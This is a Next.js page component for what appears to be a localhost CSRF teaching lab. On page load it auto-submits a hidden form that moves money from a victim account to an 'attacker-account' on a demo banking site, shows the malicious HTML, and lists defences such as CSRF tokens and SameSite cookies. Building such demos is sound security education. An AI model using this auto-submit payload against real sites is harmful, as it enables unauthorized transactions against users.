"use client";

import { useEffect, useState } from "react";
import Link from "next/link";

export default function CSRFAttack() {
  const [autoSubmitted, setAutoSubmitted] = useState(false);
  const [manualMode, setManualMode] = useState(false);

  useEffect(() => {
    if (!manualMode) {
      // Auto-submit after 2 seconds
      const timer = setTimeout(() => {
        const form = document.getElementById("csrf-form") as HTMLFormElement;
        if (form) {
          form.submit();
          setAutoSubmitted(true);
        }
      }, 2000);

      return () => clearTimeout(timer);
    }
  }, [manualMode]);

  return (
    <div className="min-h-screen bg-black text-green-400 p-8 font-mono">
      <div className="max-w-4xl mx-auto">
        <Link href="/" className="text-blue-400 hover:underline mb-4 block">
          ← Back to Attacker Home
        </Link>

        <div className="border-2 border-red-500 p-6 rounded-lg bg-gray-900/50">
          <h1 className="text-3xl font-bold mb-4 text-red-500">
            🎭 CSRF Attack in Progress
          </h1>

          <div className="bg-yellow-900/30 border border-yellow-500 p-4 rounded mb-6">
            <h2 className="font-bold mb-2">Attack Scenario:</h2>
            <ol className="list-decimal list-inside space-y-1 text-sm">
              <li>User is logged into banking site (localhost:3000)</li>
              <li>Attacker tricks user to visit this page (localhost:3002)</li>
              <li>Hidden form auto-submits to banking site</li>
              <li>Money gets transferred without user's knowledge</li>
            </ol>
          </div>

          <div className="mb-6">
            <label className="flex items-center gap-2 mb-4">
              <input
                type="checkbox"
                checked={manualMode}
                onChange={(e) => setManualMode(e.target.checked)}
                className="w-4 h-4"
              />
              <span>Manual mode (don't auto-submit)</span>
            </label>
          </div>

          {!autoSubmitted && !manualMode && (
            <div className="bg-red-900/30 border border-red-500 p-4 rounded mb-4 animate-pulse">
              <p className="font-bold">
                ⚠️ Form will auto-submit in 2 seconds...
              </p>
            </div>
          )}

          {autoSubmitted && (
            <div className="bg-red-900/30 border border-red-500 p-4 rounded mb-4">
              <p className="font-bold">
                ✓ Form submitted! Check the victim site.
              </p>
            </div>
          )}

          <div className="bg-gray-800 p-4 rounded border border-green-500">
            <h3 className="font-bold mb-2">Malicious HTML Code:</h3>
            <pre className="text-xs overflow-x-auto bg-black p-3 rounded">
              {`<!-- Hidden form that auto-submits -->
<form id="csrf-form" 
      action="http://localhost:3000/api/transfer" 
      method="POST"
      style="display:none">
  <input name="amount" value="10000" />
  <input name="to" value="attacker-account" />
  <input name="from" value="victim-account" />
</form>

<script>
  // Auto-submit after page load
  setTimeout(() => {
    document.getElementById('csrf-form').submit()
  }, 2000)
</script>`}
            </pre>
          </div>

          {/* Actual malicious form (hidden) */}
          <form
            id="csrf-form"
            action="http://localhost:3000/api/transfer"
            method="POST"
            style={{ display: "none" }}
          >
            <input name="amount" value="10000" />
            <input name="to" value="attacker-account" />
            <input name="from" value="victim-account" />
          </form>

          {manualMode && (
            <button
              onClick={() => {
                const form = document.getElementById(
                  "csrf-form"
                ) as HTMLFormElement;
                form?.submit();
                setAutoSubmitted(true);
              }}
              className="mt-4 w-full bg-red-600 hover:bg-red-700 text-white px-6 py-3 rounded font-bold"
            >
              Click to Execute Attack
            </button>
          )}

          <div className="mt-6 bg-blue-900/30 border border-blue-500 p-4 rounded">
            <h3 className="font-bold mb-2 text-blue-400">🛡️ How to Prevent:</h3>
            <ul className="list-disc list-inside space-y-1 text-sm">
              <li>Use CSRF tokens (synchronizer token pattern)</li>
              <li>Check Origin and Referer headers</li>
              <li>Use SameSite cookie attribute</li>
              <li>Require re-authentication for sensitive actions</li>
              <li>Use custom request headers</li>
            </ul>
          </div>
        </div>
      </div>
    </div>
  );
}
